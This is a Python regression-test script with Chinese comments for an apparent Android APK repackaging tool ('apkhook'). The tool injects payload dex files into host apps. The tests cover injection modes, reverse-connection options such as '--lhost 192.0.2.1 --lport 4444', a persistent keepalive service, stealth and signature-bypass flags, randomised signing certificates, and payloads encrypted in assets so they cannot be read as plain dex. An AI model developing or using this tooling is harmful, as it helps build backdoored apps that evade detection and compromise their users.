        entry = (rep.get('sigbypass') or {}).get('entry_class') or ''
        if not entry:
            problems.append('没记录入口类')
    record('v3/sig-bypass', problems)

    # 5) --cert-profile random：同 seed 幂等，且与内置证书不同
    import hashlib
    def cert_sha(path):
        with zipfile.ZipFile(path) as z:
            for n in z.namelist():
                if n.startswith('META-INF/') and n.endswith(('.RSA', '.DSA', '.EC')):
                    return hashlib.sha256(z.read(n)).hexdigest()
        return ''

    rc, out, a = build('v3/cert', ['-m', '4', '--cert-profile', 'random',
                                   '--seed', '11'], 'v3_cert1.apk')
    rc_b, out_b, b = build('v3/cert', ['-m', '4', '--cert-profile', 'random',
                                       '--seed', '11'], 'v3_cert2.apk')
    # 取随机证书这一轮的 report（下一轮 legacy 会把它覆盖掉）
    rep_random = report()
    rc_l, _out_l, c = build('v3/cert', ['-m', '4'], 'v3_cert_legacy.apk')
    problems = []
    if min(rc, rc_b, rc_l) != 0:
        problems.append(f'退出码 {rc}/{rc_b}/{rc_l}')
    else:
        sha_a, sha_b, sha_c = cert_sha(a), cert_sha(b), cert_sha(c)
        if not sha_a or not sha_c:
            problems.append('没取到证书块')
        elif sha_a != sha_b:
            problems.append('同 seed 应生成同一张证书')
        elif sha_a == sha_c:
            problems.append('random 证书不该等于内置证书')
        ks = rep_random.get('keystore') or {}
        if ks.get('profile') != 'random':
            problems.append(f"report 未记录随机证书 profile: {ks}")
        if not ks.get('sha256'):
            problems.append('report 未记录证书指纹')
    record('v3/cert-profile', problems)

    # 6) --split abi（宿主本身是 .apks 拆分包）：合并后重新拆 + 安装脚本
    host_apks = os.path.join(BUILD, 'v3_host.apks')
    split_apk = os.path.join(BUILD, 'v3_split_config.apk')
    base_apk = os.path.join(BUILD, 'v3_host_base.apk')
    with zipfile.ZipFile(apk) as src:
        entries = [(info, src.read(info.filename)) for info in src.infolist()]

    def _clone(dest, rows, extra=()):
        with zipfile.ZipFile(dest, 'w', zipfile.ZIP_DEFLATED) as out:
            for info, data in rows:
                entry = zipfile.ZipInfo(info.filename, date_time=info.date_time)
                entry.compress_type = info.compress_type
                entry.external_attr = info.external_attr
                out.writestr(entry, data)
            for name, data in extra:
                out.writestr(name, data)

    # .apks 的真实格式：base.apk 与 split_config.<abi>.apk 各自是完整 APK
    _clone(base_apk, entries)
    _clone(split_apk, entries)
    with open(base_apk, 'rb') as fp:
        base_bytes = fp.read()
    with open(split_apk, 'rb') as fp:
        split_bytes = fp.read()
    with zipfile.ZipFile(host_apks, 'w', zipfile.ZIP_STORED) as zout:
        zout.writestr('base.apk', base_bytes)
        zout.writestr('split_config.arm64_v8a.apk', split_bytes)
    rc, out = run_main_args(host_apks, ['-m', '4', '--split', 'abi',
                                        '-o', os.path.join(BUILD, 'v3_split.apk')])
    problems = [] if rc == 0 else [f'exit={rc} ' + (out.strip().splitlines() or [''])[-1]]
    if not problems:
        rep = report()
        info = rep.get('splits') or {}
        if not info.get('ok'):
            problems.append(f"拆分包未生成: {info.get('reason')}")
        if info.get('kind') != 'abi':
            problems.append(f"应走 .apks 合并分支: {info.get('kind')}")
        outdir = info.get('outdir') or ''
        if not os.path.isdir(outdir):
            problems.append(f'产物目录不存在: {outdir}')
        else:
            found = []
            for root_dir, dirs, names in os.walk(outdir):
                dirs[:] = [d for d in dirs if d != '_build']
                found.extend(names)
            if not any(n.startswith('base') and n.endswith('.apk') for n in found):
                problems.append(f'缺 base.apk: {found}')
            if not any(n.startswith('split_config') and n.endswith('.apk')
                       for n in found):
                problems.append(f'缺 split_config 块: {found}')
            if not any(n.endswith(('.sh', '.bat')) for n in found):
                problems.append(f'缺安装脚本: {found}')
    record('v3/split-abi', problems)

    # 6.1) 宿主是整包时 --split abi：按 lib/<abi>/ 出多个自洽变体（各自签名）
    multi = os.path.join(BUILD, 'v3_multiabi.apk')
    with zipfile.ZipFile(apk) as zin, zipfile.ZipFile(multi, 'w') as zout:
        rows = [(info, zin.read(info.filename)) for info in zin.infolist()]
        # 拿一份真实（16KB 对齐）的壳库做「第二个架构」的来源，避免自检报未对齐
        real_lib = [(i.filename, data) for i, data in rows
                    if i.filename.startswith('lib/') and i.filename.endswith('.so')]
        for info, data in rows:
            entry = zipfile.ZipInfo(info.filename, date_time=info.date_time)
            entry.compress_type = info.compress_type
            entry.external_attr = info.external_attr
            zout.writestr(entry, data)
        if real_lib:
            name, blob = real_lib[0]
            abi0, base_name = name.split('/')[1], name.split('/')[2]
            other = 'x86_64' if abi0 != 'x86_64' else 'armeabi-v7a'
            entry = zipfile.ZipInfo('lib/%s/%s' % (other, base_name),
                                    date_time=(2024, 1, 1, 0, 0, 0))
            entry.compress_type = zipfile.ZIP_DEFLATED
            zout.writestr(entry, blob)
    rc, out = run_main_args(multi, ['-m', '4', '--split', 'abi',
                                    '-o', os.path.join(BUILD, 'v3_abiv.apk')])
    problems = [] if rc == 0 else [f'exit={rc} ' + (out.strip().splitlines() or [''])[-1]]
    if not problems:
        rep = report()
        info = rep.get('splits') or {}
        if info.get('kind') != 'abi-variants':
            problems.append(f"kind 应为 abi-variants: {info.get('kind')}")
        if not info.get('ok'):
            problems.append(f"ABI 变体未生成: {info.get('reason')}")
        names = [n for n in (info.get('files') or []) if n.endswith('.apk')]
        if len(names) < 2:
            problems.append(f'变体不足: {names}')
        for name in names:
            path = os.path.join((info.get('outdir') or ''), 'apk', name)
            if not os.path.isfile(path):
                problems.append(f'变体不存在: {path}')
                continue
            with zipfile.ZipFile(path) as zf:
                entries = zf.namelist()
            libs = sorted({n.split('/')[1] for n in entries
                           if n.startswith('lib/')})
            abi = name.split('_')[-1].replace('.apk', '')
            if len(libs) != 1:
                problems.append(f'{name} 残留多架构: {libs}')
            elif not name.endswith(libs[0].replace('-', '_') + '.apk'):
                problems.append(f'{name} 架构不匹配: {libs}')
            if not any(n.startswith('META-INF/') and n.endswith('.RSA')
                       for n in entries):
                problems.append(f'{name} 未签名')
    record('v3/split-abi-variants', problems)

    # 6.5) 模式 1 默认明文宿主 dex（3.0 默认），加密需显式 --encrypt-dex
    rc, out = run_main_args(apk, ['-m', '1', '--lhost', '192.0.2.1',
                                 '--lport', '4444',
                                 '-o', os.path.join(BUILD, 'v3_plain.apk')])
    problems = [] if rc == 0 else [f'exit={rc}']
    if not problems:
        rep = report()
        placed = (rep.get('dex_layout') or {}).get('placed') or []
        app = [d for d in placed if d.get('kind') == 'app']
        if not app:
            problems.append('dex_layout 里没有 app dex')
        elif any(d.get('encrypted') for d in app):
            problems.append('默认模式 1 不该加密宿主 dex')
        with zipfile.ZipFile(os.path.join(BUILD, 'v3_plain.apk')) as zf:
            names = zf.namelist()
        crypt = [n for n in names if n.startswith('assets/apkhook/dex/')]
        if crypt:
            problems.append(f'默认不该产出加密 dex: {crypt}')
        plain_root = [n for n in names if n.startswith('classes') and
                      n.endswith('.dex')]
        if len(plain_root) < 3:
            problems.append(f'明文 dex 槽位不足: {plain_root}')
    record('v3/plain-dex', problems)

    # 7) --json：最后一行必须是可解析的 JSON，带 exit_code
    rc, out = run_main_args(apk, ['-m', '4', '--json',
                                  '-o', os.path.join(BUILD, 'v3_json.apk')])
    problems = [] if rc == 0 else [f'exit={rc}']
    if not problems:
        lines = [ln for ln in out.strip().splitlines() if ln.strip()]
        payload = None
        for ln in reversed(lines):
            if ln.lstrip().startswith('{'):
                try:
                    payload = json.loads(ln)
                except ValueError:
                    payload = None
                break
        if payload is None:
            problems.append('没输出 JSON 行')
        else:
            if payload.get('exit_code') != 0:
                problems.append(f"exit_code 不对: {payload.get('exit_code')}")
            if payload.get('mode') != 4:
                problems.append(f"mode 不对: {payload.get('mode')}")
    record('v3/json', problems)

    # 8) --doctor：有设备就走真机诊断（给结论、不抛异常），
    #    没设备必须给出 no-device 结论
    rc, out = run_main_args(apk, ['--doctor'])
    problems = []
    if 'Traceback' in out:
        problems.append('--doctor 抛异常了')
    if have_device():
        # 真机在线：允许失败（没装/没启动），但必须给出可读结论
        if not any(key in out for key in ('device:', 'device=', 'healthy',
                                          'advice', '建议', '安装')):
            problems.append('有设备时没给出诊断结论')
        else:
            print('  v3/doctor: 真机诊断（有设备接入，按在线口径校验）')
    else:
        if 'no-device' not in out and '没有可用设备' not in out:
            problems.append('没给出无设备结论')
    record('v3/doctor', problems)

    # 9) --gui：装了 PySide6 就跳过，没装必须优雅退化，不能抛 traceback
    try:
        import importlib.util as _il
        have_pyside = _il.find_spec('PySide6') is not None
    except Exception:  # noqa: BLE001
        have_pyside = False
    if have_pyside:
        print('  v3/gui-fallback: SKIP（已安装 PySide6）')
    else:
        rc, out = run_main_args(apk, ['--gui'])
        problems = []
        if rc == 0:
            problems.append('没有 PySide6 时 --gui 不该成功')
        if 'Traceback' in out:
            problems.append('--gui 退化路径抛异常了')
        if 'PySide6' not in out:
            problems.append('提示里应告诉用户缺 PySide6')
        record('v3/gui-fallback', problems)

    # 10) GUI 拼参数：与 CLI 完全一致（纯函数，不需要 PySide6）
    problems = []
    try:
        if PROJ not in sys.path:
            sys.path.insert(0, PROJ)
        from apkhook.gui import BuildCommand
        cmd = BuildCommand({'apk': 'a.apk', 'mode': 6, 'lhost': '1.2.3.4',
                            'lport': 4444, 'keepalive': 'full', 'stealth': True,
                            'split': 'abi'})
        joined = ' '.join(cmd)
        for token in ('-n a.apk', '-m 6', '--lhost 1.2.3.4', '--lport 4444',
                      '--keepalive full', '--split abi', '--stealth'):
            if token not in joined:
                problems.append(f'缺参数 {token}')
    except Exception as exc:  # noqa: BLE001
        problems.append(f'BuildCommand 不可用: {exc}')
    record('v3/gui-command', problems)

    return total


def main():
    failures = []
    os.makedirs(BUILD, exist_ok=True)
    only = [a for a in sys.argv[1:] if not a.startswith('-')]
    selected = {k: v for k, v in VARIANTS.items() if not only or k in only}
    if not selected:
        print('未知形态: %s\n可选: %s' % (only, ', '.join(VARIANTS)))
        return 2
    for name, cfg in selected.items():
        apk = build_variant(name, cfg)
        print('=' * 70)
        print(f'[{name}] built {os.path.basename(apk)} '
              f'({os.path.getsize(apk)} B)')
        for mode in MODES:
            # 模式 1/3 从 3.0 起默认明文宿主 dex（Android 10+ 隐藏 API 不可依赖），
            # 加密布局仍要保证可构建，所以主用例显式开 --encrypt-dex 守住旧断言。
            extra = ['--encrypt-dex'] if mode in (1, 3) else []
            rc, output = run_main(apk, mode, extra)
            tag = f'{name}/mode{mode}'
            if rc != 0:
                failures.append(f'{tag}: main.py exit={rc}\n' +
                                '\n'.join(output.strip().splitlines()[-12:]))
                print(f'  mode{mode}: FAIL exit={rc}')
                continue

            rep = report_of()
            prod = rep['output'] if 'output' in rep else None
            tmpdir = os.path.join(BUILD, f'{name}_m{mode}_out')
            if os.path.isdir(tmpdir):
                shutil.rmtree(tmpdir)
            os.makedirs(tmpdir, exist_ok=True)
            verify, info = check_output(os.path.join(PROJ, 'WorkDir', 'AllFinish.apk'),
                                        tmpdir)
            problems = list(verify['problems'])
            exp = EXPECT[name]

            # 注入策略：模式 1 由壳反射启动（不改宿主 dex），模式 2 走 provider
            if mode == 1:
                strat = rep['inject'].get('strategy')
                if strat != 'shell-reflect':
                    problems.append(f"模式 1 注入策略 {strat} != shell-reflect")
                if rep['inject'].get('host_dex_modified') is not False:
                    problems.append('模式 1 不应改动宿主 dex')
            elif mode == 2:
                strat = rep['inject'].get('strategy')
                if strat != 'content-provider':
                    problems.append(f"模式 2 注入策略 {strat} != content-provider")
            # targetSdk 上调
            if verify['manifest']['target_sdk'] != exp['target_sdk']:
                problems.append(
                    f"targetSdk={verify['manifest']['target_sdk']} != 期望 {exp['target_sdk']}")
            # 壳 Application
            if mode in (1, 3):
                if verify['manifest']['application'] != 'com.sakuqi.steady.SteadyApplication':
                    problems.append('application 未被替换为壳')
            else:
                # mode2/5 不换壳：原 Application 必须保留
                want_app = 'com.example.demo.DemoApp' if cfg['app_name'] else None
                if verify['manifest']['application'] != want_app:
                    problems.append(
                        f"mode{mode} 应保留原 Application {want_app}，"
                        f"实际 {verify['manifest']['application']}")
            # exported：targetSdk>=31 且带 intent-filter 的组件必须有显式值
            if verify['manifest']['target_sdk'] >= 31:
                for comp in info['components']:
                    if comp['has_intent_filter'] and comp['exported'] is None:
                        problems.append(f"组件缺 android:exported: {comp['tag']} {comp['name']}")
            # dex 布局：mode1 = 壳(根 classes.dex) + 原 dex(加密, assets/*.bin) + payload(加密)
            #           mode3 = 壳 + 原 dex(加密)；mode2 = 原 dex + payload(明文);
            #           mode5 = 原 dex(原样) + payload(明文)
            original = 2 if cfg['multidex'] else 1
            want = original + (1 if mode in (1, 3) else 0)
            if mode in (1, 2, 5):
                want += 1          # payload 独立 dex
            if mode == 1:
                want += 1          # wrapper（保活服务）明文 dex
            if mode == 6:
                want += 1          # wrapper（provider + loader）明文 dex
            dexes = [d['name'] for d in verify['dexes']]
            if len(dexes) != want:
                problems.append(f'dex 数量 {dexes} != 期望 {want}')
            if mode in (1, 3):
                # 关键：根目录只能有壳自己的 classes.dex，其余 dex 必须藏在
                # assets/apkhook/dex/*.bin —— 否则 ART 打开 APK 时整包加载失败。
                root = [d['name'] for d in verify['dexes'] if d['kind'] == 'root']
                # 模式 1 另有 wrapper（保活服务）明文 dex；模式 3 只有壳
                want_root = ['classes.dex', 'classes2.dex'] if mode == 1 else ['classes.dex']
                if root != want_root:
                    problems.append(
                        f'mode{mode} 根目录应是 {want_root}，实际 {root}')
                asset = [d['name'] for d in verify['dexes'] if d['kind'] == 'asset']
                if len(asset) != want - len(want_root):
                    problems.append(
                        f'mode{mode} assets 里应有 {want - len(want_root)} 个加密 dex，'
                        f'实际 {asset}')
                plain = [d['name'] for d in verify['dexes'] if d['plaintext']]
                if plain != want_root:
                    problems.append(f'mode{mode} 明文 dex 应是 {want_root}，实际 {plain}')
                if mode == 1:
                    keep = rep.get('keepalive_service')
                    if not keep:
                        problems.append('mode1 缺 keepalive_service')
                    svc = (rep.get('manifest_patch') or {}).get('service') or {}
                    if svc.get('foreground_service_type') != 1:
                        problems.append(f'mode1 service 缺 foregroundServiceType: {svc}')
                    meta = {m['name']: m['value']
                            for m in (rep.get('manifest_patch') or {}).get('meta_data', [])}
                    if meta.get('apkhook_keep') != keep:
                        problems.append(f'mode1 meta apkhook_keep 不对: {meta}')
            if mode in (5, 6):
                # 宿主 dex 必须逐字节不变，payload/wrapper 必须明文
                src_sha = dex_sha(apk)
                out_sha = dex_sha(os.path.join(PROJ, 'WorkDir', 'AllFinish.apk'))
                for name_, h in src_sha.items():
                    if out_sha.get(name_) != h:
                        problems.append(f'mode{mode} 改动了宿主 dex {name_}')
                plain = [d['name'] for d in verify['dexes'] if d['plaintext']]
                if len(plain) != want:
                    problems.append(f'mode{mode} 所有 dex 都应明文，实际明文 {plain}')
                # 必须声明 provider，且不能拷壳库
                provs = [c for c in info['components'] if c['tag'] == 'provider']
                if not provs:
                    problems.append(f'mode{mode} 未在清单中声明 provider')
                elif not provs[0]['name'].endswith('Provider'):
                    problems.append(f"provider name 异常: {provs[0]['name']}")
                if rep['inject'].get('host_dex_modified') is not False:
                    problems.append(f'mode{mode} report 应标记 host_dex_modified=false')
            if mode == 6:
                # payload 必须是加密后放在 assets 里，而不是一个能直接读的 dex
                with zipfile.ZipFile(os.path.join(PROJ, 'WorkDir', 'AllFinish.apk')) as zf:
                    names = zf.namelist()
                    if 'assets/apkhook/payload.bin' not in names:
                        problems.append('mode6 缺少 assets/apkhook/payload.bin')
                    else:
                        blob = zf.read('assets/apkhook/payload.bin')
                        if len(blob) == 0:
                            problems.append('mode6 payload.bin 为空')
                        if blob[:4] == b'dex\n':
                            problems.append('mode6 payload.bin 未加密（明文 dex）')
                if rep['inject'].get('strategy') != 'assets-encrypted-payload':
                    problems.append(
                        f"mode6 strategy 应为 assets-encrypted-payload，"
                        f"实际 {rep['inject'].get('strategy')}")
            # .so：只有换壳的模式（1/3）才需要壳库
            so_names = [l['name'] for l in verify['alignment']['libs']]
            has_shell_lib = any(n.endswith('libsteady-lib.so') for n in so_names)
            if mode in (1, 3):
                if not has_shell_lib:
                    problems.append('缺少壳 libsteady-lib.so')
            elif has_shell_lib:
                problems.append(f'mode{mode} 不换壳，不应拷入 libsteady-lib.so')

            if problems:
                failures.append(f'{tag}: ' + '; '.join(problems))
                print(f'  mode{mode}: FAIL ' + '; '.join(problems))
            else:
                print(f"  mode{mode}: PASS  dex={dexes} "
                      f"targetSdk={verify['manifest']['target_sdk']} "
                      f"so={len(so_names)}")

    # 2.0 新功能回归：用 base 形态的夹具（lib 里有 4KB 页 .so，正好验证模式 4）
    extra_total = 0
    if not only or 'base' in only:
        print('=' * 70)
        print('[extra] 2.0 新功能')
        base_apk = os.path.join(BUILD, 'base.apk')
        if not os.path.isfile(base_apk):
            base_apk = build_variant('base', VARIANTS['base'])
        extra_total = extra_cases(failures, base_apk)

    # 3.0 新功能回归：stealth / keepalive full / hiddenapi / sig-bypass /
    # 随机证书 / 拆分包 / --json / --doctor
    v3_total = 0
    if not only or 'base' in only:
        print('=' * 70)
        print('[v3] 3.0 新能力')
        base_apk = os.path.join(BUILD, 'base.apk')
        if not os.path.isfile(base_apk):
            base_apk = build_variant('base', VARIANTS['base'])
        v3_total = v3_cases(failures, base_apk)

    print('=' * 70)
    if failures:
        print(f'FAILED {len(failures)} case(s):')
        for f in failures:
            print(' -', f)
        return 1
    print(f'ALL PASS ({len(selected) * len(MODES) + extra_total + v3_total} cases)')
    return 0


if __name__ == '__main__':
    sys.stdout.reconfigure(encoding='utf-8')
    raise SystemExit(main())
